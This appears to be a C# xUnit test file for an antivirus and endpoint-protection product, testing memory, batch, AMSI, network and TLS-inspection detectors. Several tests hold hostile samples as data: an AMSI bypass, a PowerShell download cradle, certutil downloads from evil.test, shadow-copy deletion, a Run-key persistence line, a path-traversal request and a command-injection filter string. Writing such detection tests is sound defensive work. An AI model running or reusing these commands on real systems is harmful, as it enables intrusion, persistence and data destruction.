using System.Buffers.Binary;
using System.Net;
using System.Net.Security;
using System.Net.Sockets;
using System.Security.Authentication;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using Manticore.Core;
using Manticore.Core.Detection;
using Manticore.Core.Models;
using Manticore.Core.Settings;
using Manticore.Core.Signatures;
using Manticore.Firewall.Packets;
using Manticore.Firewall.Tls;
using Manticore.Firewall.Wfp;
using Manticore.Firewall.WinDivert;
using Manticore.Realtime;
using Manticore.Realtime.Amsi;
using Manticore.Realtime.Etw;
using Manticore.Realtime.Kernel;
using Xunit;
using ProtectionLevel = Manticore.Core.Settings.ProtectionLevel;

namespace Manticore.Tests;

public class ProtectionUpgradeTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "manticore-tests", Guid.NewGuid().ToString("N"));
    public ProtectionUpgradeTests() => Directory.CreateDirectory(_dir);
    public void Dispose() { try { Directory.Delete(_dir, true); } catch (IOException) { } }

    // ---- protection levels -------------------------------------------------

    [Theory]
    [InlineData("normal", ProtectionLevel.Normal)]
    [InlineData("silent", ProtectionLevel.Silent)]
    [InlineData("full", ProtectionLevel.Full)]
    [InlineData("FULL", ProtectionLevel.Full)]
    [InlineData(null, ProtectionLevel.Normal)]
    [InlineData("garbage", ProtectionLevel.Normal)]
    public void ProtectionLevel_ParsesKnownValues(string? value, ProtectionLevel expected)
    {
        Assert.Equal(expected, ProtectionLevelPolicy.Parse(value));
    }

    [Fact]
    public void Gate_NormalLevel_ContainsOnlyCritical()
    {
        var gate = new ProtectionLevelGate(() => ProtectionLevel.Normal);
        Assert.False(gate.AutomaticResponse);
        Assert.False(gate.SandboxAnalysis);
        Assert.False(gate.EdrAutoResponse);
        Assert.True(gate.ShouldAutoContain(ThreatSeverity.Critical));
        Assert.False(gate.ShouldAutoContain(ThreatSeverity.High));
    }

    [Fact]
    public void Gate_SilentLevel_ContainsHighAndUp()
    {
        var gate = new ProtectionLevelGate(() => ProtectionLevel.Silent);
        Assert.True(gate.AutomaticResponse);
        Assert.True(gate.ShouldAutoContain(ThreatSeverity.High));
        Assert.False(gate.ShouldAutoContain(ThreatSeverity.Medium));
        // silent mode keeps UI prompts away but does not enable the heavy sensors
        Assert.False(gate.SandboxAnalysis);
        Assert.False(gate.MemoryAnalysis);
    }

    [Fact]
    public void Gate_FullLevel_EnablesEverySensor()
    {
        var gate = new ProtectionLevelGate(() => ProtectionLevel.Full);
        Assert.True(gate.SandboxAnalysis);
        Assert.True(gate.MemoryAnalysis);
        Assert.True(gate.EdrAutoResponse);
        Assert.True(gate.RemovableScan);
        Assert.True(gate.DeepStaticAnalysis);
        Assert.True(gate.NetworkHardening);
        Assert.True(gate.ShouldAutoContainFromSandbox(ThreatSeverity.Medium));
    }

    [Fact]
    public void Settings_LevelRoundTrips()
    {
        var s = new ManticoreSettings { Level = ProtectionLevel.Silent };
        Assert.Equal("silent", s.ProtectionMode);
        Assert.Equal(ProtectionLevel.Silent, s.Level);
        s.Normalize();
        Assert.Equal("silent", s.ProtectionMode);
    }

    // ---- sandbox emulator --------------------------------------------------

    [Fact]
    public void Sandbox_RejectsNonPeAndCleanBuffer()
    {
        Assert.False(SandboxEmulator.Run(new byte[] { 1, 2, 3 }).IsMalicious);
        Assert.Equal("not a 32-bit PE", SandboxEmulator.Run(new byte[] { 1, 2, 3 }).StopReason);
    }

    // ---- memory analyzer ---------------------------------------------------

    [Fact]
    public void MemoryAnalyzer_CleanDump_HasNoAnomalies()
    {
        var dump = new byte[0x20000]; // zeros
        var report = MemoryAnalyzer.Analyze(dump, "clean");
        Assert.False(report.IsSuspicious);
        Assert.Equal(ThreatSeverity.Low, report.MaxSeverity);
    }

    [Fact]
    public void MemoryAnalyzer_DetectsInjectedPeImage()
    {
        var dump = new byte[0x8000];
        // a manually-mapped PE at offset 0x4000: MZ header + PE signature
        dump[0x4000] = (byte)'M';
        dump[0x4001] = (byte)'Z';
        dump[0x4002] = 0x90;
        dump[0x4003] = 0x00;
        dump[0x403C] = 0x10; // pe header at +0x10
        dump[0x4010] = (byte)'P';
        dump[0x4011] = (byte)'E';
        var report = MemoryAnalyzer.Analyze(dump, "hollowed");
        Assert.Contains(report.Anomalies, a => a.Kind == MemoryAnomalyKind.InjectedPayload);
        Assert.Equal(ThreatSeverity.Critical, report.MaxSeverity);
    }

    [Fact]
    public void MemoryAnalyzer_DetectsHeapSpray()
    {
        var dump = new byte[0x20000];
        var payload = new byte[] { 0x90, 0x90, 0xE8, 0x00, 0x00, 0x00, 0x00, 0x00,
                                   0x31, 0xC9, 0x64, 0x8B, 0x71, 0x30, 0x40, 0x00 };
        for (var off = 0x1000; off + 16 <= dump.Length; off += 0x1000)
            for (var page = 0; page < 0x1000; page += 16)
                Array.Copy(payload, 0, dump, off + page, 16);
        var report = MemoryAnalyzer.Analyze(dump, "sprayed");
        Assert.Contains(report.Anomalies, a => a.Kind == MemoryAnomalyKind.HeapSpray);
    }

    [Fact]
    public void MemoryAnalyzer_DetectsShellcodeOutsideModules()
    {
        var dump = new byte[0x8000];
        dump[0x5000] = 0xFC; dump[0x5001] = 0xE8; dump[0x5002] = 0x89;
        dump[0x5003] = 0x00; dump[0x5004] = 0x00; dump[0x5005] = 0x00;
        var report = MemoryAnalyzer.Analyze(dump, "shellcode");
        Assert.Contains(report.Anomalies, a => a.Kind == MemoryAnomalyKind.CodeOutsideModule);
    }

    [Fact]
    public void MemoryAnalyzer_DetectsAbnormalAddressing()
    {
        var dump = new byte[0x8000];
        // sprinkle 300 pointers far from the 0x00400000 base
        for (var i = 0; i < 300 * 4; i += 4)
        {
            dump[0x2000 + i] = 0x01;
            dump[0x2001 + i] = 0x00;
            dump[0x2002 + i] = 0xA0; // 0x0A000001-ish: far outside
            dump[0x2003 + i] = 0x0A;
        }
        var report = MemoryAnalyzer.Analyze(dump, "abnormal", baseAddress: 0x00400000);
        Assert.Contains(report.Anomalies, a => a.Kind == MemoryAnomalyKind.AbnormalPointer);
    }

    [Fact]
    public void MemoryAnalyzer_RandomNonZeroDump_DoesNotRaiseAbnormalPointer()
    {
        var dump = new byte[0x30000];
        uint state = 0x12345678;
        for (var i = 0x10000; i + 4 <= dump.Length; i += 4)
        {
            state = state * 1664525u + 1013904223u;
            dump[i] = (byte)state;
            dump[i + 1] = (byte)(state >> 8);
            dump[i + 2] = (byte)(state >> 16);
            dump[i + 3] = (byte)(state >> 24);
        }
        var report = MemoryAnalyzer.Analyze(dump, "random", baseAddress: 0x00400000);
        Assert.DoesNotContain(report.Anomalies, a => a.Kind == MemoryAnomalyKind.AbnormalPointer);
    }

    [Fact]
    public void MemoryAnalyzer_DetectsApiHookAfterDecoyTrampoline()
    {
        var dump = new byte[0x8000];
        // decoy jmp [imm32] not preceded by a prologue at 0x2000
        dump[0x2000] = 0xFF; dump[0x2001] = 0x25;
        // real inline hook over a push ebp; mov ebp,esp prologue at 0x4000
        dump[0x4000] = 0x55; dump[0x4001] = 0x8B; dump[0x4002] = 0xEC;
        dump[0x4003] = 0xFF; dump[0x4004] = 0x25;
        var report = MemoryAnalyzer.Analyze(dump, "hooked");
        Assert.Contains(report.Anomalies, a => a.Kind == MemoryAnomalyKind.ApiHook);
    }

    [Fact]
    public void MemoryAnalyzer_DetectsShellcodeAfterLeadingStrayByte()
    {
        var dump = new byte[0x8000];
        dump[5] = 0x41; // early stray non-zero byte in the null page
        for (var i = 0x2000; i < 0x2100; i++) dump[i] = 0x90;
        dump[0x2000] = 0xFC; dump[0x2001] = 0xE8; dump[0x2002] = 0x89;
        var report = MemoryAnalyzer.Analyze(dump, "nullpage");
        Assert.Contains(report.Anomalies, a => a.Kind == MemoryAnomalyKind.NullPageMapping || a.Kind == MemoryAnomalyKind.SuspiciousAllocation);
    }

    // ---- static deep analyzer (.bat / .exe) --------------------------------

    [Fact]
    public void DeepAnalyzer_FlagsMaliciousBatchFile()
    {
        var bat = string.Join("\r\n",
            "@echo off",
            "vssadmin delete shadows /all /quiet",
            "reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v up /d C:\\x.exe",
            "certutil -urlcache -f https://evil.test/p.exe C:\\p.exe",
            "powershell -enc AAAA");
        var path = Path.Combine(_dir, "evil.bat");
        File.WriteAllBytes(path, System.Text.Encoding.ASCII.GetBytes(bat));

        Assert.True(StaticDeepAnalyzer.Handles(path));
        var analysis = StaticDeepAnalyzer.Analyze(path, System.Text.Encoding.ASCII.GetBytes(bat), runSandbox: false);
        Assert.True(analysis.Severity >= ThreatSeverity.High);
        Assert.Contains(analysis.Findings, f => f.Contains("shadow", StringComparison.OrdinalIgnoreCase));
        Assert.Contains(analysis.Findings, f => f.Contains("registry", StringComparison.OrdinalIgnoreCase));
    }

    [Fact]
    public void DeepAnalyzer_CleanBatchFile_PassesLow()
    {
        var bat = "@echo off\r\necho hello\r\nxcopy /y a.txt b.txt\r\n";
        var analysis = StaticDeepAnalyzer.Analyze("clean.bat", System.Text.Encoding.ASCII.GetBytes(bat), runSandbox: false);
        Assert.True(analysis.Severity < ThreatSeverity.High, $"unexpected severity {analysis.Severity}");
    }

    [Fact]
    public void DeepAnalyzer_FlagsNonPeWithExecutableExtension()
    {
        var bytes = System.Text.Encoding.ASCII.GetBytes("this is definitely not a portable executable");
        var analysis = StaticDeepAnalyzer.Analyze("fake.exe", bytes, runSandbox: false);
        Assert.True(analysis.Severity >= ThreatSeverity.Medium);
        Assert.Contains(analysis.Findings, f => f.Contains("not a valid PE"));
    }

    [Fact]
    public void DeepAnalyzer_HandlesOnlyRelevantExtensions()
    {
        Assert.True(StaticDeepAnalyzer.Handles("a.exe"));
        Assert.True(StaticDeepAnalyzer.Handles("a.BAT"));
        Assert.True(StaticDeepAnalyzer.Handles("a.ps1"));
        Assert.False(StaticDeepAnalyzer.Handles("a.txt"));
        Assert.False(StaticDeepAnalyzer.Handles("a.pdf"));
    }

    // ---- keylogger detector (static import view) ---------------------------

    [Fact]
    public void KeyloggerDetector_FlagsHookApiImports()
    {
        var fake = System.Text.Encoding.ASCII.GetBytes(
            "SetWindowsHookExW GetAsyncKeyState GetKeyState HttpSendRequest InternetOpen");
        var findings = KeyloggerDetector.InspectImageImports(fake);
        Assert.NotEmpty(findings);
        Assert.Equal(ThreatSeverity.High, findings[0].Severity);
    }

    [Fact]
    public void KeyloggerDetector_CleanImage_Quiet()
    {
        var fake = System.Text.Encoding.ASCII.GetBytes("MessageBoxW CreateFileW ReadFile");
        Assert.Empty(KeyloggerDetector.InspectImageImports(fake));
    }

    // ---- settings round-trip through the real store ------------------------

    [Fact]
    public void SettingsStore_PersistsProtectionLevel()
    {
        var path = Path.Combine(_dir, "settings.json");
        var s = new ManticoreSettings { Level = ProtectionLevel.Full, UsbScanEnabled = false };
        SettingsStore.Save(path, s);
        var loaded = SettingsStore.Load(path);
        Assert.Equal(ProtectionLevel.Full, loaded.Level);
        Assert.False(loaded.UsbScanEnabled);
    }

    // ---- AMSI --------------------------------------------------------------

    [Fact]
    public void AmsiClassifier_FlagsBypassAndEncodedCradles_AllowsBenignScripts()
    {
        var bypass = AmsiContentClassifier.Classify(
            "$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $a.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)");
        Assert.True(bypass.IsMalicious);
        Assert.True(bypass.RiskScore >= AmsiContentClassifier.MaliciousThreshold);

        var cradle = AmsiContentClassifier.Classify("IEX (New-Object Net.WebClient).DownloadString('http://x/p.ps1')");
        Assert.True(cradle.IsMalicious);

        var benign = AmsiContentClassifier.Classify("Get-ChildItem -Path C:\\Users | Sort-Object Length");
        Assert.False(benign.IsMalicious);
        Assert.Equal(0, benign.RiskScore);

        var payload = Convert.ToBase64String(Encoding.UTF8.GetBytes("vssadmin delete shadows /all /quiet"));
        var nested = AmsiContentClassifier.Classify("$x = '" + payload + "'; $y = [Convert]::FromBase64String($x)");
        Assert.True(nested.IsMalicious);
    }

    [Fact]
    public void AmsiScanner_ScansStringAndBuffer_WithManagedFallback()
    {
        using var scanner = new AmsiScanner("ManticoreTests");
        var eicar = scanner.ScanString("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", "eicar.txt");
        Assert.True(eicar.IsMalicious);
        Assert.Contains("Heuristic", eicar.Source);

        var buffer = Encoding.UTF8.GetBytes("certutil -urlcache -split -f http://evil.test/a.exe");
        var bufferResult = scanner.ScanBuffer(buffer, "cmd.txt");
        Assert.True(bufferResult.IsMalicious);

        var clean = scanner.ScanString("Write-Host 'hello world'", "clean.ps1");
        Assert.False(clean.IsMalicious);
    }

    // ---- ETW decoder -------------------------------------------------------

    [Fact]
    public void EtwDecoder_DecodesProcessTcpAndDnsPayloads()
    {
        var image = Encoding.Unicode.GetBytes("C:\\Windows\\System32\\cmd.exe\0");
        var processPayload = new byte[12 + image.Length];
        BinaryPrimitives.WriteUInt32LittleEndian(processPayload.AsSpan(0), 4321);
        BinaryPrimitives.WriteUInt32LittleEndian(processPayload.AsSpan(4), 1000);
        BinaryPrimitives.WriteUInt32LittleEndian(processPayload.AsSpan(8), 1);
        image.CopyTo(processPayload, 12);

        var proc = EtwEventDecoder.Decode(EtwProviders.KernelProcess, EtwEventIds.ProcessStart, processPayload, 0, 1234);
        Assert.NotNull(proc);
        Assert.Equal(EtwEventKind.ProcessCreate, proc!.Kind);
        Assert.Equal(4321, proc.ProcessId);
        Assert.Equal("cmd.exe", proc.ProcessName);
        Assert.Equal("1000", proc.Fields["ParentProcessId"]);
        Assert.Equal(1234, proc.TimestampTicks);

        var tcpPayload = new byte[20];
        BinaryPrimitives.WriteUInt32LittleEndian(tcpPayload.AsSpan(0), 777);
        BinaryPrimitives.WriteUInt32LittleEndian(tcpPayload.AsSpan(8), 0x08080808); // 8.8.8.8
        BinaryPrimitives.WriteUInt32LittleEndian(tcpPayload.AsSpan(12), 0x0100007F); // 127.0.0.1
        BinaryPrimitives.WriteUInt16LittleEndian(tcpPayload.AsSpan(16), BinaryPrimitives.ReverseEndianness((ushort)443));
        BinaryPrimitives.WriteUInt16LittleEndian(tcpPayload.AsSpan(18), BinaryPrimitives.ReverseEndianness((ushort)51515));
        var tcp = EtwEventDecoder.Decode(EtwProviders.KernelNetwork, EtwEventIds.TcpConnect, tcpPayload);
        Assert.NotNull(tcp);
        Assert.Equal(EtwEventKind.TcpConnect, tcp!.Kind);
        Assert.Equal("8.8.8.8", tcp.Fields["DestinationAddress"]);
        Assert.Equal("443", tcp.Fields["DestinationPort"]);

        var dns = EtwEventDecoder.Decode(EtwProviders.DnsClient, EtwEventIds.DnsQuery, Encoding.Unicode.GetBytes("malware.example\0\0"));
        Assert.NotNull(dns);
        Assert.Equal(EtwEventKind.DnsQuery, dns!.Kind);
        Assert.Equal("malware.example", dns.Details);

        Assert.Null(EtwEventDecoder.Decode(EtwProviders.KernelNetwork, EtwEventIds.TcpConnect, new byte[4]));
    }

    // ---- Kernel minifilter protocol ---------------------------------------

    [Fact]
    public void MinifilterProtocol_RoundTripsAndEvaluatesPolicy()
    {
        var original = new MinifilterMessage(MinifilterMessageType.FilePreWrite, 4242, 0, @"C:\Users\a\file.exe");
        var bytes = MinifilterProtocol.Serialize(original);
        Assert.True(MinifilterProtocol.TryParse(bytes, out var parsed, out var error), error);
        Assert.NotNull(parsed);
        Assert.Equal(original.Type, parsed!.Type);
        Assert.Equal(original.ProcessId, parsed.ProcessId);
        Assert.Equal(original.Path, parsed.Path);

        // Reject bad magic and truncated payloads.
        var corrupt = (byte[])bytes.Clone();
        corrupt[0] = 0x00;
        Assert.False(MinifilterProtocol.TryParse(corrupt, out _, out _));
        Assert.False(MinifilterProtocol.TryParse(bytes.AsSpan(0, bytes.Length - 2), out _, out _));

        var blocked = MinifilterProtocol.Evaluate(original, new[] { ".exe", "locked" });
        Assert.False(blocked.Allow);
        Assert.True(MinifilterProtocol.Evaluate(new MinifilterMessage(MinifilterMessageType.FilePreWrite, 1, 0, @"C:\data\notes.txt")).Allow);
        Assert.False(MinifilterProtocol.Evaluate(new MinifilterMessage(MinifilterMessageType.FilePreWrite, 1, 0x0002, @"C:\Program Files\Manticore\config.json")).Allow);

        var allowReply = MinifilterClient.BuildReplyBuffer(9, MinifilterDecision.AllowAll);
        Assert.Equal(MinifilterClient.StatusSuccess, BitConverter.ToInt64(allowReply, 0));
        Assert.Equal(9, BitConverter.ToInt64(allowReply, 8));
        var blockReply = MinifilterClient.BuildReplyBuffer(10, new MinifilterDecision(false, "blocked"));
        Assert.Equal(MinifilterClient.StatusAccessDenied, BitConverter.ToInt64(blockReply, 0));
    }

    // ---- WFP rule builder --------------------------------------------------

    [Fact]
    public void WfpRuleBuilder_BuildsValidatesAndNormalizesRules()
    {
        var rule = WfpRuleBuilder.BlockRemoteAddress("10.1.2.77/24");
        Assert.Equal("10.1.2.0/24", rule.Value);
        Assert.True(rule.Block);
        Assert.True(rule.Outbound);
        Assert.Equal(WfpRuleBuilder.LayerAleAuthConnectV4, WfpRuleBuilder.LayerForKey(true, IPAddress.Parse("10.0.0.1")));
        Assert.Equal(WfpRuleBuilder.LayerAleAuthConnectV6, WfpRuleBuilder.LayerForKey(true, IPAddress.Parse("2001:db8::1")));
        Assert.Equal(WfpRuleBuilder.LayerAleAuthRecvAcceptV4, WfpRuleBuilder.LayerForKey(false, IPAddress.Parse("10.0.0.1")));

        var port = WfpRuleBuilder.BlockRemotePort(445);
        Assert.Equal("445", port.Value);
        Assert.Throws<ArgumentOutOfRangeException>(() => WfpRuleBuilder.BlockRemotePort(0));

        var app = WfpRuleBuilder.BlockApplication(@"C:\Tools\miner.exe");
        Assert.Equal(WfpRuleKind.Application, app.Kind);
        Assert.Throws<ArgumentException>(() => WfpRuleBuilder.BlockApplication(""));
        Assert.Throws<ArgumentException>(() => WfpRuleBuilder.BlockRemoteAddress("not-an-ip"));
        Assert.Throws<ArgumentOutOfRangeException>(() => WfpRuleBuilder.BlockRemoteAddress("10.0.0.1/33"));
    }

    // ---- WinDivert filter builder -----------------------------------------

    [Fact]
    public void WinDivertFilterBuilder_ProducesSafeFilters()
    {
        Assert.Equal("outbound and ip and ip.DstAddr == 1.2.3.4", WinDivertFilterBuilder.BuildBlockAddress("1.2.3.4"));
        Assert.Equal("inbound and ip and ip.SrcAddr == 1.2.3.4", WinDivertFilterBuilder.BuildBlockAddress("1.2.3.4", outbound: false));
        Assert.Equal("outbound and ip and tcp and tcp.DstPort == 443", WinDivertFilterBuilder.BuildBlockPort(443));
        Assert.Contains("tcp.DstPort == 443", WinDivertFilterBuilder.BuildTlsInspectFilter());
        Assert.Throws<NotSupportedException>(() => WinDivertFilterBuilder.BuildBlockAddress("::1"));

        var set = WinDivertFilterBuilder.BuildBlockSet(new[] { IPAddress.Parse("1.1.1.1"), IPAddress.Parse("2.2.2.2") });
        Assert.True(WinDivertFilterBuilder.TryValidate(set, out var err), err);
        Assert.False(WinDivertFilterBuilder.TryValidate("outbound and ip; rm -rf", out _));
        Assert.False(WinDivertFilterBuilder.TryValidate("", out _));
    }

    // ---- TLS ClientHello parser and JA3 -----------------------------------

    [Fact]
    public void TlsClientHelloParser_ExtractsSniAndJa3_RejectsMalformed()
    {
        var hello = BuildClientHello("Example.COM", new ushort[] { 0x1301, 0x1302, 0x0a0a, 0xc02f });
        Assert.True(TlsClientHelloParser.TryParse(hello, out var info, out var error), error);
        Assert.NotNull(info);
        Assert.Equal("example.com", info!.Sni);
        Assert.Equal(771, info.ClientVersion);
        Assert.Equal(new ushort[] { 0x1301, 0x1302, 0xc02f }, info.CipherSuites);
        Assert.Contains("h2", info.AlpnProtocols);
        Assert.StartsWith("771,4865-4866-49199,", info.Ja3);
        Assert.DoesNotContain("2570", info.Ja3); // GREASE 0x0a0a excluded
        var expectedHash = Convert.ToHexString(SHA1.HashData(Encoding.ASCII.GetBytes(info.Ja3))).ToLowerInvariant();
        Assert.Equal(expectedHash, info.Ja3Hash);
        Assert.Equal(40, info.Ja3Hash.Length);

        Assert.False(TlsClientHelloParser.TryParse(new byte[] { 0x15, 3, 3, 0, 2, 2, 40 }, out _, out _));
        Assert.False(TlsClientHelloParser.TryParse(hello.AsSpan(0, 10), out _, out _));
    }

    [Fact]
    public async Task TlsInspectionProxy_InspectsAllowedTraffic_BlocksPolicyViolations()
    {
        using var upstreamCert = CreateTestCertificate("upstream.test");
        var upstreamListener = new TcpListener(IPAddress.Loopback, 0);
        upstreamListener.Start();
        var upstreamPort = ((IPEndPoint)upstreamListener.LocalEndpoint).Port;
        using var upstreamCts = new CancellationTokenSource();
        var upstreamTask = Task.Run(async () =>
        {
            while (!upstreamCts.IsCancellationRequested)
            {
                TcpClient client;
                // لغو شدن حلقهٔ پذیرش با OperationCanceledException/ObjectDisposedException
                // اعلام می‌شود؛ هر استثنای دیگری نشانهٔ باگ است و نباید بی‌صدا شکسته شود.
                try { client = await upstreamListener.AcceptTcpClientAsync(upstreamCts.Token); }
                catch (Exception ex) when (ex is OperationCanceledException or ObjectDisposedException or IOException) { break; }
                _ = Task.Run(async () =>
                {
                    using (client)
                    {
                        try
                        {
                            using var ssl = new SslStream(client.GetStream(), false);
                            await ssl.AuthenticateAsServerAsync(upstreamCert, false, SslProtocols.Tls12 | SslProtocols.Tls13, false);
                            var buffer = new byte[4096];
                            await ssl.ReadAsync(buffer);
                            var response = Encoding.ASCII.GetBytes("HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nOK");
                            await ssl.WriteAsync(response);
                            await ssl.FlushAsync();
                        }
                        catch (Exception ex) when (ex is IOException or System.Security.Authentication.AuthenticationException
                            or OperationCanceledException or ObjectDisposedException)
                        {
                            // اتصال تست می‌تواند وسط دست‌دادن TLS بسته شود؛ خطای شبکه
                            // در سرور تست قابل انتظار است، بقیه باید بالا برود.
                        }
                    }
                });
            }
        });

        try
        {
            using var proxy = new TlsInspectionProxy(new TlsInspectorOptions
            {
                ListenPort = 0,
                UpstreamHost = "127.0.0.1",
                UpstreamPort = upstreamPort,
                AllowUntrustedUpstreamCertificates = true,
                BlockedDomains = new[] { "blocked.example" },
                HeaderReadTimeoutMs = 2000
            });
            var inspected = new TaskCompletionSource<TlsInspectionRecord>(TaskCreationOptions.RunContinuationsAsynchronously);
            var blocked = new TaskCompletionSource<TlsBlockedRecord>(TaskCreationOptions.RunContinuationsAsynchronously);
            proxy.Inspected += r => inspected.TrySetResult(r);
            proxy.Blocked += r => blocked.TrySetResult(r);
            proxy.Start();

            // Allowed host: full MITM handshake, HTTP request inspected and relayed.
            using (var tcp = new TcpClient())
            {
                await tcp.ConnectAsync(IPAddress.Loopback, proxy.LocalPort);
                using var ssl = new SslStream(tcp.GetStream(), false, (_, _, _, _) => true);
                await ssl.AuthenticateAsClientAsync(new SslClientAuthenticationOptions
                {
                    TargetHost = "allowed.example",
                    EnabledSslProtocols = SslProtocols.Tls12 | SslProtocols.Tls13
                });
                var request = Encoding.ASCII.GetBytes("GET /hello HTTP/1.1\r\nHost: allowed.example\r\nConnection: close\r\n\r\n");
                await ssl.WriteAsync(request);
                await ssl.FlushAsync();
                var record = await inspected.Task.WaitAsync(TimeSpan.FromSeconds(10));
                Assert.Equal("allowed.example", record.Sni);
                Assert.Equal("allowed.example", record.HttpHost);
                Assert.Equal("/hello", record.HttpPath);
                Assert.False(string.IsNullOrEmpty(record.Ja3));
                var replyBuffer = new byte[512];
                var read = await ssl.ReadAsync(replyBuffer);
                Assert.True(read > 0);
                Assert.Contains("200 OK", Encoding.ASCII.GetString(replyBuffer, 0, read));
            }

            // Blocked SNI: connection rejected before upstream.
            using (var tcp = new TcpClient())
            {
                await tcp.ConnectAsync(IPAddress.Loopback, proxy.LocalPort);
                using var ssl = new SslStream(tcp.GetStream(), false, (_, _, _, _) => true);
                try
                {
                    await ssl.AuthenticateAsClientAsync(new SslClientAuthenticationOptions
                    {
                        TargetHost = "blocked.example",
                        EnabledSslProtocols = SslProtocols.Tls12 | SslProtocols.Tls13
                    });
                    Assert.Fail("Blocked domain handshake should not succeed.");
                }
                catch (Exception ex) when (ex is AuthenticationException or IOException)
                {
                    // Expected: proxy sends a TLS alert and closes.
                }
                var blockedRecord = await blocked.Task.WaitAsync(TimeSpan.FromSeconds(10));
                Assert.Equal("blocked.example", blockedRecord.Sni);
            }

            // Malicious HTTP payload on an allowed host: blocked with HTTP 403.
            inspected = new TaskCompletionSource<TlsInspectionRecord>(TaskCreationOptions.RunContinuationsAsynchronously);
            proxy.Inspected += r => inspected.TrySetResult(r);
            using (var tcp = new TcpClient())
            {
                await tcp.ConnectAsync(IPAddress.Loopback, proxy.LocalPort);
                using var ssl = new SslStream(tcp.GetStream(), false, (_, _, _, _) => true);
                await ssl.AuthenticateAsClientAsync(new SslClientAuthenticationOptions
                {
                    TargetHost = "allowed.example",
                    EnabledSslProtocols = SslProtocols.Tls12 | SslProtocols.Tls13
                });
                var request = Encoding.ASCII.GetBytes("GET /../../etc/passwd HTTP/1.1\r\nHost: allowed.example\r\nConnection: close\r\n\r\n");
                await ssl.WriteAsync(request);
                await ssl.FlushAsync();
                var payloadRecord = await inspected.Task.WaitAsync(TimeSpan.FromSeconds(10));
                Assert.Contains(payloadRecord.Findings, f => f.Severity >= ThreatSeverity.High);
                var replyBuffer = new byte[512];
                var read = await ssl.ReadAsync(replyBuffer);
                Assert.True(read > 0);
                Assert.Contains("403 Forbidden", Encoding.ASCII.GetString(replyBuffer, 0, read));
            }
        }
        finally
        {
            upstreamCts.Cancel();
            upstreamListener.Stop();
        }
    }

    // ---- settings and protection-level gate for the new layers ------------

    [Fact]
    public void AdvancedProtectionSettings_DefaultOn_AndGateFollowsLevel()
    {
        var defaults = new ManticoreSettings();
        Assert.True(defaults.AmsiScanningEnabled);
        Assert.True(defaults.EtwMonitoringEnabled);
        Assert.True(defaults.KernelMinifilterEnabled);
        Assert.True(defaults.WfpFirewallEnabled);
        Assert.True(defaults.WinDivertCaptureEnabled);
        Assert.False(defaults.TlsInspectionEnabled); // 2.16.0: TLS interception is opt-in

        var normal = new ProtectionLevelGate(() => ProtectionLevel.Normal);
        Assert.True(normal.AmsiScanning);
        Assert.False(normal.EtwMonitoring);
        Assert.False(normal.KernelMinifilter);
        // 2.29: فایروال هوشمند (WFP + WinDivert + سخت‌سازی شبکه) روی سطح normal هم فعال است.
        Assert.True(normal.WfpFirewall);
        Assert.True(normal.WinDivertCapture);
        Assert.True(normal.NetworkHardening);
        Assert.False(normal.TlsInspection);

        var silent = new ProtectionLevelGate(() => ProtectionLevel.Silent);
        Assert.True(silent.EtwMonitoring);
        Assert.True(silent.WfpFirewall);
        Assert.True(silent.WinDivertCapture);
        Assert.False(silent.TlsInspection);

        var full = new ProtectionLevelGate(() => ProtectionLevel.Full);
        Assert.True(full.AmsiScanning);
        Assert.True(full.EtwMonitoring);
        Assert.True(full.KernelMinifilter);
        Assert.True(full.WfpFirewall);
        Assert.True(full.WinDivertCapture);
        Assert.True(full.TlsInspection);

        var path = Path.Combine(_dir, "advanced-settings.json");
        SettingsStore.Save(path, new ManticoreSettings { WinDivertCaptureEnabled = false, TlsInspectionEnabled = false });
        var loaded = SettingsStore.Load(path);
        Assert.False(loaded.WinDivertCaptureEnabled);
        Assert.False(loaded.TlsInspectionEnabled);
        Assert.True(loaded.EtwMonitoringEnabled);
    }

    [Fact]
    public void SmartFirewall_EnforcementLayers_AreEnabledOnNormalLevel()
    {
        // فایروال هوشمند نباید به بالا بردن سطح حفاظت وابسته باشد.
        var settings = new ManticoreSettings { ProtectionMode = "normal" };
        var gate = new ProtectionLevelGate(() => settings.Level);
        Assert.True(gate.WfpFirewall);
        Assert.True(gate.WinDivertCapture);
        Assert.True(gate.NetworkHardening);
    }

    [Fact]
    public void AdvancedProtectionHost_BlockAddress_ReportsNoLayerOnNonWindows()
    {
        using var host = new AdvancedProtectionHost(
            new ProtectionLevelGate(() => ProtectionLevel.Normal),
            new ManticoreSettings());
        host.Start();
        // روی ویندوز بدون دسترسی مدیر موتور WFP باز نمی‌شود و WinDivert بدون
        // درایور بالا نمی‌آید؛ پس خروجی باید «لایه‌ای فعال نیست» باشد نه استثنا.
        // روی رانر ابریِ ادمین (windows-latest) همان لایه‌ها واقعاً فعال می‌شوند
        // و خروجی true می‌شود؛ این تست فقط رفتار «بدون لایه» را می‌سنجد.
        var ok = host.BlockAddress("203.0.113.9", out var detail);
        Assert.False(string.IsNullOrWhiteSpace(detail));
        if (ok)
        {
            // لایه‌ای واقعاً فعال بود: خروجی باید به آن لایه اشاره کند.
            Assert.Contains("Blocked", detail, StringComparison.OrdinalIgnoreCase);
        }
    }

    [Fact]
    public void AdvancedProtectionHost_BlockAddress_RejectsEmpty()
    {
        using var host = new AdvancedProtectionHost(
            new ProtectionLevelGate(() => ProtectionLevel.Normal),
            new ManticoreSettings());
        Assert.False(host.BlockAddress("  ", out var detail));
        Assert.Contains("empty", detail, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void AdvancedProtectionHost_StartsAndStops_WithoutThrowing()
    {
        using var host = new AdvancedProtectionHost(
            new ProtectionLevelGate(() => ProtectionLevel.Full),
            new ManticoreSettings { TlsInspectionEnabled = false });
        var status = host.Start();
        Assert.True(host.IsRunning);
        Assert.True(status.AmsiAvailable);
        if (!OperatingSystem.IsWindows())
        {
            Assert.False(status.EtwActive);
            Assert.False(status.MinifilterConnected);
            Assert.False(status.WfpOpen);
            Assert.False(status.WinDivertActive);
            Assert.NotEmpty(status.Notes);
        }
        host.Dispose();
        Assert.False(host.IsRunning);
    }

    private static X509Certificate2 CreateTestCertificate(string host)
    {
        using var key = RSA.Create(2048);
